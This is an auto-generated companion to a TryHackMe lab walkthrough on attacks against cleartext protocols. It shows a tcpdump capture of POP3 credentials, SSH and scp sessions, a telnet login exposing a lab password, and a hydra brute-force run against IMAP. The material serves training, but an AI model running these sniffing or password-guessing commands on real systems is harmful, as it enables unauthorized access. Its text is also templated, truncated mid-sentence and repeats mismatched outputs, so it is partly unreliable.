# Protocols and Servers 2

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D9C35B049437BCB0`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Protocols and Servers 2.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Protocols%20and%20Servers%202.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `network_forensics`
**Platform:** Unknown
**Difficulty:** 

## Description

The Protocols and Servers room covered many protocols: Telnet HTTP FTP SMTP POP3 IMAP Servers implementing these protocols are subject to different kinds of attacks. To name a few, consider: Sniffing Attack (Network Packet Capture) Man-in-the-Middle (MITM) Attack Password Attack (Authentication Attack) Vulnerabilities From a security perspective, we always need to think about what we aim to protect; consider the security triad: Confidentiality, Integrity, and Availability (CIA). Confidentiality refers to keeping the contents of the communications accessible to the intended parties. Integrity is the idea of assuring any data sent is accurate, consistent, and complete when reaching its destina

## Concept

The Protocols and Servers room covered many protocols: Telnet HTTP FTP SMTP POP3 IMAP Servers implementing these protocols are subject to different kinds of attacks. To name a few, consider: Sniffing Attack (Network Packet Capture) Man-in-the-Middle (MITM) Attack Password Attack (Authentication Attack) Vulnerabilities From a security perspective, we always need to think about what we aim to protect; consider the security triad: Confidentiality, Integrity, and Availability (CIA). Confidentiality refers to keeping the contents of the communications accessible to the intended parties. Integrity is the idea of assuring any data sent is accurate, consistent, and complete when reaching its destina

## Objective

Reproduce the documented solution for Protocols and Servers 2 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Sniffing Attack
- Secure Shell (SSH)
- Secure Shell (SSH) (command 2)
- Secure Shell (SSH) (command 3)

## Tools

burpsuite, netcat, file, wireshark, tshark, tcpdump, hydra

## Phases

### exploitation: Sniffing Attack

Sniffing attack refers to using a network packet capture tool to collect information about the target. When a protocol communicates in cleartext, the data exchanged can be captured by a third party to analyse. A simple network packet capture can reveal information, such as the content of private messages and login credentials, if the data isn't encrypted in transit. A sniffing attack can be conducted using an Ethernet (802.3) network card, provided that the user has proper permissions (root perm

**Expected:** pentester@TryHackMe$ sudo tcpdump port 110 -A
[...]
09:05:15.132861 IP {target_ip}.58386 > {target_ip}.pop3: Flags [P.], seq 1:13, ack 19, win 502, options [nop,nop,TS val 423360697 ecr 3958275530], length 12
E..@.V@.@.g.
...
......n......"............
.;....}.USER frank

09:05:15.133465 IP {target_ip}.pop3 > {target_ip}.58386: Flags [.], ack 13, win 510, options [nop,nop,TS val 3958280553 ecr 423360697], length 0
E..4..@.@.O~
...
....n....".........?P.....
...i.;..
09:05:15.133610 IP {target_ip}.pop3 > {target_ip}.58386: Flags [P.], seq 19:43, ack 13, win 510, options [nop,nop,TS val 3958280553 ecr 423360697], length 24
E..L..@.@.Oe
...
....n...."......... {target_ip}.pop3: Flags [.], ack 43, win 502, options [nop,nop,TS val 423360698 ecr 3958280553], length 0
E..4.W@.@.g.
...
......n......".....??.....
.;.....i
09:05:22.852695 IP {target_ip}.58386 > {target_ip}.pop3: Flags [P.], seq 13:28, ack 43, win 502,

### exploitation: Secure Shell (SSH)

Secure Shell (SSH) was created to provide a secure way for remote system administration. In other words, it lets you securely connect to another system over the network and execute commands on the remote system. Put simply, the “S” in SSH stands for secure, which can be summarized simply as: You can confirm the identity of the remote server Exchanged messages are encrypted and can only be decrypted by the intended recipient Both sides can detect any modification in the messages The above three p

Documented artifact:
user@TryHackMe$ ssh mark@{target_ip}
mark@{target_ip}'s password: <REDACTED_SECRET>

The programs included with the Debian GNU/Linux system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
permitted by applicable law.
Last login: Mon Sep 20 13:53:17 2021
mark@debian8:~$

**Expected:** user@TryHackMe$ scp document.txt mark@{target_ip}:/home/mark
mark@{target_ip}'s password: 
<REDACTED_SECRET>                                        100% 1997KB  70.4MB/s   00:00

### exploitation: Secure Shell (SSH) (command 2)

Secure Shell (SSH) was created to provide a secure way for remote system administration. In other words, it lets you securely connect to another system over the network and execute commands on the remote system. Put simply, the “S” in SSH stands for secure, which can be summarized simply as: You can confirm the identity of the remote server Exchanged messages are encrypted and can only be decrypted by the intended recipient Both sides can detect any modification in the messages The above three p

Documented artifact:
┌──(kali㉿kali)-[~]
└─$ ssh mark@{target_ip}                       
The authenticity of host '{target_ip} ({target_ip})' can't be established.
ED25519 key fingerprint is SHA256:4UOWo7gUWFiNuFQIBMTV3Ltoc6FqZcgLeK6eFr+7paU.
This key is not known by any other names
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '{target_ip}' (ED25519) to the list of known hosts.
mark@{target_ip}'s password: 
<REDACTED_SECRET> to Ubuntu 20.04.3 LTS (GNU/Linux 5.4.0-84-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/advantage

  System information as of Wed 31 Aug 2022 04:42:22 PM UTC

  System load:  0.08              Processes:             128
  Usage of /:   40.6% of 6.53GB   Users logged in:       0
  Memory usage: 23%               IPv4 address for eth0: {target_ip}
  Swap usage:   0%

 * Super-optimized for small spaces - read h

**Expected:** user@TryHackMe$ scp document.txt mark@{target_ip}:/home/mark
mark@{target_ip}'s password: 
<REDACTED_SECRET>                                        100% 1997KB  70.4MB/s   00:00

### exploitation: Secure Shell (SSH) (command 3)

Secure Shell (SSH) was created to provide a secure way for remote system administration. In other words, it lets you securely connect to another system over the network and execute commands on the remote system. Put simply, the “S” in SSH stands for secure, which can be summarized simply as: You can confirm the identity of the remote server Exchanged messages are encrypted and can only be decrypted by the intended recipient Both sides can detect any modification in the messages The above three p

Documented artifact:
┌──(kali㉿kali)-[~]
└─$ scp mark@{target_ip}:/home/mark/book.txt .    
mark@{target_ip}'s password: 
<REDACTED_SECRET>                                100%  415KB 302.9KB/s   00:01

**Expected:** user@TryHackMe$ scp document.txt mark@{target_ip}:/home/mark
mark@{target_ip}'s password: 
<REDACTED_SECRET>                                        100% 1997KB  70.4MB/s   00:00

### exploitation: Password Attack

We discussed network packet captures and MITM attacks as well as how these attacks can be mitigated using TLS and SSH. The third type of attack that we will cover in this room is a password attack. Many protocols require you to authenticate. Authentication is proving who you claim to be. When we are using protocols such as POP3, we should not be given access to the mailbox before verifying our identity. The POP3 example from the Protocols and Servers room is repeated below for your convenience.

Documented artifact:
pentester@TryHackMe$ telnet {target_ip} 110
Trying {target_ip}...
Connected to MACHINE_IP.
Escape character is '^]'.
+OK MACHINE_IP Mail Server POP3 Wed, 15 Sep 2021 11:05:34 +0300 
USER frank
+OK frank
PASS D2xc9CgD
+OK 1 messages (179) octets
STAT
+OK 1 179
LIST
+OK 1 messages (179) octets
1 179
.
RETR 1
+OK
From: Mail Server 
To: Frank 
subject: Sending email with Telnet
Hello Frank,
I am just writing to say hi!
.
QUIT
+OK MACHINE_IP closing connection
Connection closed by foreign host.

**Expected:** ┌──(kali㉿kali)-[~]
└─$ hydra -t 16 -l lazie -P /usr/share/wordlists/rockyou.txt -vV {target_ip} imap
Hydra v9.3 (c) 2022 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2022-08-31 12:56:45
[INFO] several providers have implemented cracking protection, check with a small wordlist first - and stay legal!
[DATA] max 16 tasks per 1 server, overall 16 tasks, 14344399 login tries (l:1/p:14344399), ~896525 tries per task
[DATA] attacking imap://{target_ip}:143/
[VERBOSE] Resolving addresses ... [VERBOSE] resolving done
[ATTEMPT] target {target_ip} - login "lazie" - pass "123456" - 1 of 14344399 [child 0] (0/0)
[ATTEMPT] target {target_ip} - login "lazie" - pass "12345" - 2 of 14344399 [child 1] (0/0)
[ATTEMPT] target {target_ip} - login "lazie" - pass "123456789" - 3 of 14344399 [child 2

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Protocols and Servers 2.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Protocols%20and%20Servers%202.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
